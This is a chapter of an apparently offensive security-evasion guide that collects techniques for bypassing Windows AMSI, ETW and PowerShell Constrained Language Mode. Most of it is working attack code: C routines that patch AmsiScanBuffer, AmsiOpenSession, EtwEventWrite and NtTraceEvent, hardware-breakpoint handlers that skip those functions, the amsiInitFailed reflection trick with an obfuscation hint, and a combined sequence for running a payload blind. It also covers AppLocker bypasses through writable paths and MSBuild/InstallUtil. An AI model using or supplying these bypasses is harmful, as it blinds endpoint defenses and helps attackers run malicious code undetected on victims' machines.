# 18 - AMSI & ETW Bypasses

This chapter consolidates every practical bypass for AMSI and ETW into a single reference. Chapters 09 and 10 covered what these defenses are and how they work; this chapter is focused on defeating them.

## AMSI Bypass Compilation

### 1. AmsiScanBuffer Memory Patch

The classic and most widely used bypass. Overwrite the beginning of `AmsiScanBuffer` in `amsi.dll` so it returns immediately without scanning.

**Patch to return E_INVALIDARG:**
```c
// AmsiScanBuffer returns HRESULT. E_INVALIDARG (0x80070057) makes
// the caller think the scan request was invalid → skip the scan.

void PatchAmsiScanBuffer() {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    BYTE *pFunc = (BYTE*)GetProcAddress(hAmsi, "AmsiScanBuffer");
    
    DWORD old;
    VirtualProtect(pFunc, 6, PAGE_EXECUTE_READWRITE, &old);
    
    // mov eax, 0x80070057; ret
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    memcpy(pFunc, patch, sizeof(patch));
    
    VirtualProtect(pFunc, 6, old, &old);
}
```

**Patch to return S_OK with AMSI_RESULT_CLEAN:**
```c
// Alternative: make it return S_OK (0x0) and set result to AMSI_RESULT_CLEAN
// This is cleaner - the caller thinks the scan succeeded and content is clean

void PatchAmsiScanBufferClean() {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    BYTE *pFunc = (BYTE*)GetProcAddress(hAmsi, "AmsiScanBuffer");
    
    DWORD old;
    VirtualProtect(pFunc, 3, PAGE_EXECUTE_READWRITE, &old);
    
    // xor eax, eax; ret  → returns S_OK (0)
    // The result parameter stays at its initialized value (0 = AMSI_RESULT_CLEAN)
    BYTE patch[] = { 0x31, 0xC0, 0xC3 };
    memcpy(pFunc, patch, sizeof(patch));
    
    VirtualProtect(pFunc, 3, old, &old);
}
```

**Detection:** EDRs hook `VirtualProtect` and monitor writes to `amsi.dll`'s code section. The patch itself is flagged.

### 2. AmsiOpenSession Patch

Patch `AmsiOpenSession` instead. If the session can't be opened, no scans happen in that session.

```c
void PatchAmsiOpenSession() {
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    BYTE *pFunc = (BYTE*)GetProcAddress(hAmsi, "AmsiOpenSession");
    
    DWORD old;
    VirtualProtect(pFunc, 1, PAGE_EXECUTE_READWRITE, &old);
    
    // ret → function returns immediately with whatever was in RAX
    *(BYTE*)pFunc = 0xC3;
    
    VirtualProtect(pFunc, 1, old, &old);
}
```

Less targeted by EDR signatures than `AmsiScanBuffer` patches because fewer tools use this approach.

### 3. amsiInitFailed Flag (PowerShell-Specific)

Set an internal PowerShell flag that indicates AMSI failed to initialize:

```powershell
# Using reflection to access the private static field
$ref = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$field = $ref.GetField('amsiInitFailed','NonPublic,Static')
$field.SetValue($null, $true)
```

After this, PowerShell skips all AMSI scans because it thinks AMSI isn't available.

**Obfuscated versions** (the plain version above is itself signatured by Defender):
```powershell
# String concatenation to avoid signature
$a = 'Sy'+'stem.Ma'+'nage'+'ment.Au'+'tomtic'+'on.Am'+'siUt'+'ils'
# ... (various obfuscation techniques)
```

**Detection:** The reflection-based approach generates ETW events for .NET reflection calls. EDR can match the pattern: "reflection accessing AmsiUtils.amsiInitFailed."

### 4. Hardware Breakpoint AMSI Bypass

Use CPU debug registers to intercept `AmsiScanBuffer` without modifying any memory:

```c
// Set a hardware breakpoint on AmsiScanBuffer
void SetHWBP_AMSI() {
    void *pAmsiScanBuffer = GetProcAddress(
        GetModuleHandleA("amsi.dll"), "AmsiScanBuffer");
    
    // Install vectored exception handler FIRST
    AddVectoredExceptionHandler(1, AmsiBreakpointHandler);
    
    // Set hardware breakpoint (DR0)
    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    GetThreadContext(GetCurrentThread(), &ctx);
    
    ctx.Dr0 = (DWORD64)pAmsiScanBuffer;
    ctx.Dr7 = (ctx.Dr7 & ~0xF) | 0x1;    // Enable DR0 as execution breakpoint
    
    SetThreadContext(GetCurrentThread(), &ctx);
}

LONG CALLBACK AmsiBreakpointHandler(EXCEPTION_POINTERS *ep) {
    // Check if the exception is from our breakpoint on AmsiScanBuffer
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        void *pAmsiScanBuffer = GetProcAddress(
            GetModuleHandleA("amsi.dll"), "AmsiScanBuffer");
        
        if ((void*)ep->ContextRecord->Rip == pAmsiScanBuffer) {
            // AmsiScanBuffer(context, buffer, length, contentName, session, *result)
            // result is the 6th argument → on the stack (5th+ args go on stack in x64)
            
            // Set the result to AMSI_RESULT_CLEAN (0)
            // 6th arg on x64: [RSP + 0x28] after the CALL pushed the return address
            // But since we're AT the function entry (before prologue), 
            // the stack layout has the return address at [RSP]
            // and arg6 (result pointer) is at [RSP + 0x30] (shadow + 6th arg)
            DWORD *pResult = *(DWORD**)(ep->ContextRecord->Rsp + 0x30 + 8);
            *pResult = 0;  // AMSI_RESULT_CLEAN
            
            // Return S_OK
            ep->ContextRecord->Rax = S_OK;
            
            // Skip the function - jump to the return address
            ep->ContextRecord->Rip = *(DWORD64*)ep->ContextRecord->Rsp;
            ep->ContextRecord->Rsp += 8;  // pop return address
            
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```

**Why this is stealthier:**
- No bytes modified in `amsi.dll` - integrity checks see clean code
- Hardware breakpoints are per-thread, stored in debug registers (DR0-DR3)
- The EDR can't detect the bypass by scanning `amsi.dll` for patches

**Detection:**
- EDR can read debug registers and notice breakpoints on security-relevant functions
- Some EDRs set their own hardware breakpoints, limiting the 4 available slots (DR0-DR3)
- The vectored exception handler is registered in a global list - EDR can inspect it

### 5. Forcing amsi.dll Unload

If `amsi.dll` isn't loaded, AMSI can't scan:

```c
// Try to unload amsi.dll (usually fails because of reference counting)
FreeLibrary(GetModuleHandleA("amsi.dll"));

// Or prevent it from loading:
// Hook LdrLoadDll to return failure when amsi.dll is requested
```

This rarely works in practice because PowerShell keeps a reference to `amsi.dll`.

### 6. AMSI Provider Deregistration

AMSI brokers scans to registered providers (Defender, EDR). Remove the provider:

```
Registry key: HKLM\SOFTWARE\Microsoft\AMSI\Providers\

Each provider has a GUID subkey:
  {2781761E-28E0-4109-99FE-B9D127C57AFE}  ← Windows Defender
  {XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}  ← EDR's provider

Delete the provider's GUID key → AMSI has no provider to forward scans to
→ all scans return clean because no provider objected
```

Requires administrator privileges. Very noisy - registry changes are logged.

### 7. AMSI Bypass via CLR Patching (.NET)

For .NET Assembly.Load bypass, patch the CLR's AMSI integration point:

```c
// The CLR calls AmsiScanBuffer through clr.dll's internal wrapper
// Patching at the CLR level can bypass AMSI for .NET specifically

// Find the CLR's internal scan function and patch it
// This varies by .NET version
```

## ETW Bypass Compilation

### 1. EtwEventWrite Patch

Patch `EtwEventWrite` in `ntdll.dll` to return immediately:

```c
void PatchEtwEventWrite() {
    void *pEtwEventWrite = GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "EtwEventWrite");
    
    DWORD old;
    VirtualProtect(pEtwEventWrite, 1, PAGE_EXECUTE_READWRITE, &old);
    
    // ret → function returns immediately, no event generated
    *(BYTE*)pEtwEventWrite = 0xC3;
    
    VirtualProtect(pEtwEventWrite, 1, old, &old);
}
```

**What this blinds:**
- PowerShell script block logging events
- .NET assembly load events
- User-mode ETW providers in the current process

**What this does NOT blind:**
- Kernel-mode ETW providers (Microsoft-Windows-Threat-Intelligence)
- Events from other processes
- Kernel callbacks (separate from ETW)
- Sysmon (has its own kernel driver)

### 2. NtTraceEvent / NtTraceControl Patch

`EtwEventWrite` calls `NtTraceEvent` internally. Patching at this level is more thorough:

```c
void PatchNtTraceEvent() {
    void *pNtTraceEvent = GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtTraceEvent");
    
    DWORD old;
    VirtualProtect(pNtTraceEvent, 1, PAGE_EXECUTE_READWRITE, &old);
    *(BYTE*)pNtTraceEvent = 0xC3;
    VirtualProtect(pNtTraceEvent, 1, old, &old);
}
```

Same limitation: only affects user-mode providers in the current process.

### 3. Hardware Breakpoint ETW Bypass

Same approach as AMSI - hardware breakpoint on `EtwEventWrite`:

```c
void SetHWBP_ETW() {
    void *pEtwEventWrite = GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "EtwEventWrite");
    
    AddVectoredExceptionHandler(1, EtwBreakpointHandler);
    
    CONTEXT ctx;
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    GetThreadContext(GetCurrentThread(), &ctx);
    
    // Use DR1 (DR0 might be used for AMSI bypass)
    ctx.Dr1 = (DWORD64)pEtwEventWrite;
    ctx.Dr7 = (ctx.Dr7 & ~0xF0) | 0x4;    // Enable DR1
    
    SetThreadContext(GetCurrentThread(), &ctx);
}

LONG CALLBACK EtwBreakpointHandler(EXCEPTION_POINTERS *ep) {
    if (ep->ExceptionRecord->ExceptionCode == EXCEPTION_SINGLE_STEP) {
        void *pEtwEventWrite = GetProcAddress(
            GetModuleHandleA("ntdll.dll"), "EtwEventWrite");
        
        if ((void*)ep->ContextRecord->Rip == pEtwEventWrite) {
            ep->ContextRecord->Rax = 0;  // STATUS_SUCCESS
            ep->ContextRecord->Rip = *(DWORD64*)ep->ContextRecord->Rsp;
            ep->ContextRecord->Rsp += 8;
            return EXCEPTION_CONTINUE_EXECUTION;
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}
```

### 4. ETW Provider Patching

Each ETW provider has an enable flag. Set the provider's enable flag to 0:

```c
// Every provider has a REGHANDLE with an internal structure
// that includes an "IsEnabled" flag.
// Patching this flag disables the provider without patching any code.

// The .NET runtime provider's REGHANDLE can be found by searching
// clr.dll / coreclr.dll's data section for the provider GUID.
// Set the enabled flag to 0 → no events generated.
```

This is provider-specific and requires finding internal structures, but it's stealthier than code patching because no code bytes are modified.

### 5. ETW Session Disruption

ETW events flow through sessions (trace sessions). Disrupting the session prevents events from reaching consumers:

```c
// Stop the specific trace session that the EDR is consuming
// Requires knowing the session name

EVENT_TRACE_PROPERTIES props;
memset(&props, 0, sizeof(props));
props.Wnode.BufferSize = sizeof(props);

// Stop the session (requires admin)
ControlTraceA(0, "EDR_Session_Name", &props, EVENT_TRACE_CONTROL_STOP);
```

Requires administrator privileges and knowing the EDR's session name. Very noisy.

### 6. ETW Thread Patching (Per-Thread Disable)

Each thread has a flag in the TEB that controls whether ETW events are generated:

```c
// TEB offset for EtwTraceData varies by Windows version
// Setting it to NULL can prevent per-thread ETW event generation

// This is fragile and version-dependent
```

## Combining AMSI and ETW Bypasses

For a PowerShell or .NET attack, you need to bypass both:

```c
// Complete bypass sequence:

// 1. Bypass ETW first (prevents logging of subsequent operations)
PatchEtwEventWrite();
// OR hardware breakpoint:
SetHWBP_ETW();

// 2. Bypass AMSI (prevents content scanning)
PatchAmsiScanBuffer();
// OR hardware breakpoint:
SetHWBP_AMSI();

// 3. Now run your PowerShell/C# payload
//    - No ETW events generated (script block logging blinded)
//    - No AMSI scanning (content not inspected)
//    - EDR user-mode visibility: significantly reduced

// But remember:
// - Kernel ETW (Threat Intelligence provider) still sees syscalls
// - Kernel callbacks still fire for process/thread/image events
// - EDR's ntdll hooks still intercept API calls
// - This only blinds user-mode telemetry in THIS process
```

## Constrained Language Mode Bypass

CLM restricts PowerShell's capabilities. Bypassing it allows full-featured PowerShell execution.

### 1. PowerShell Version Downgrade

PowerShell v2 doesn't support CLM:

```powershell
# Launch PowerShell v2 (requires .NET 2.0/3.5 installed)
powershell.exe -Version 2 -Command "your script here"
```

Usually blocked on hardened systems (old .NET versions removed).

### 2. Custom PowerShell Runspace

Build a C# application that hosts its own PowerShell runspace without CLM:

```csharp
using System.Management.Automation;
using System.Management.Automation.Runspaces;

// Create a runspace that doesn't enforce CLM
Runspace rs = RunspaceFactory.CreateRunspace();
rs.Open();

PowerShell ps = PowerShell.Create();
ps.Runspace = rs;
ps.AddScript("$ExecutionContext.SessionState.LanguageMode");
// Returns: FullLanguage
```

This works because CLM is enforced by the PowerShell host (powershell.exe) based on AppLocker/WDAC policy. A custom host may not enforce it.

### 3. Writable + Allowed Directory Abuse

AppLocker rules often allow execution from specific paths. If any of these paths is writable:

```
C:\Windows\Temp          ← sometimes writable
C:\Windows\Tasks         ← sometimes writable
C:\Windows\tracing       ← sometimes writable
C:\Windows\System32\spool\drivers\color ← writable by default
```

Copy your script or binary to an allowed path and execute from there. The script runs in Full Language Mode because AppLocker considers it trusted.

### 4. MSBuild / InstallUtil Execution

Microsoft-signed binaries that execute arbitrary code:

```bash
# MSBuild - executes inline C# from a .csproj file
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.csproj

# InstallUtil - executes a .NET assembly's installer
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe
```

These bypass CLM because they're not PowerShell - they're compiled .NET execution. They bypass AppLocker because they're Microsoft-signed binaries in trusted locations.

### 5. Switch to Compiled Tools

The simplest bypass: don't use PowerShell. Use compiled C#/.NET tools:
- Rubeus instead of PowerShell Kerberos scripts
- Seatbelt instead of PowerShell enumeration
- SharpHound instead of PowerShell BloodHound collectors

CLM restricts PowerShell, not compiled executables.

## The Kernel-Mode Limitation

Every bypass in this chapter operates in **user mode**. They blind user-mode providers and hooks, but kernel-mode telemetry remains:

```
Bypassed (user mode):
  ✓ PowerShell script block logging (ETW patch)
  ✓ .NET assembly load events (ETW patch)
  ✓ AMSI content scanning (AMSI patch)
  ✓ User-mode ETW providers

NOT bypassed (kernel mode):
  ✗ Microsoft-Windows-Threat-Intelligence ETW provider
  ✗ Kernel callbacks (PsSetCreateProcessNotifyRoutineEx, etc.)
  ✗ Object callbacks (ObRegisterCallbacks)
  ✗ Minifilter file monitoring
  ✗ Sysmon kernel driver events
  ✗ Kernel-mode ETW providers
```

For kernel-mode bypass, you need kernel access - see Chapter 08 (BYOVD, kernel exploits).

## Bypass Decision Matrix

| Scenario | AMSI Bypass | ETW Bypass | Additional |
|----------|------------|-----------|-----------|
| Running PowerShell scripts | Patch AmsiScanBuffer | Patch EtwEventWrite | Disable Script Block Logging |
| Loading .NET assemblies (Rubeus, etc.) | AMSI patch (CLR integration) | ETW patch (.NET Runtime provider) | Consider compiled EXE instead |
| Running in CLM | CLM bypass first (MSBuild, runspace) | Then AMSI + ETW | Or use compiled tools |
| Maximum stealth | Hardware breakpoints (no memory patches) | Hardware breakpoints | Limited by 4 debug registers |
| Quick and dirty (CTF/lab) | amsiInitFailed reflection | Not needed | Fast, but immediately detected in real scenarios |

---

## Key Takeaways

1. AMSI and ETW are complementary defenses - bypass both for full user-mode blindness
2. Memory patching (AmsiScanBuffer, EtwEventWrite) is the simplest approach but detectable via integrity checks
3. Hardware breakpoint bypasses are stealthier - no memory modification - but limited to 4 breakpoints (shared with AMSI)
4. All user-mode bypasses have a hard limit: kernel-mode ETW and callbacks remain fully operational
5. CLM is a PowerShell-specific defense - bypass via compiled tools, custom runspaces, or trusted binary abuse
6. Bypass ETW before AMSI - ETW might log the AMSI bypass itself
7. In practice, switching from PowerShell to compiled C# tools eliminates the need for most of these bypasses

---

[← Previous: 17 - Sleep Obfuscation](17-sleep-obfuscation.md) | [Next: 19 - C2 Frameworks & Infrastructure →](19-c2-frameworks.md)
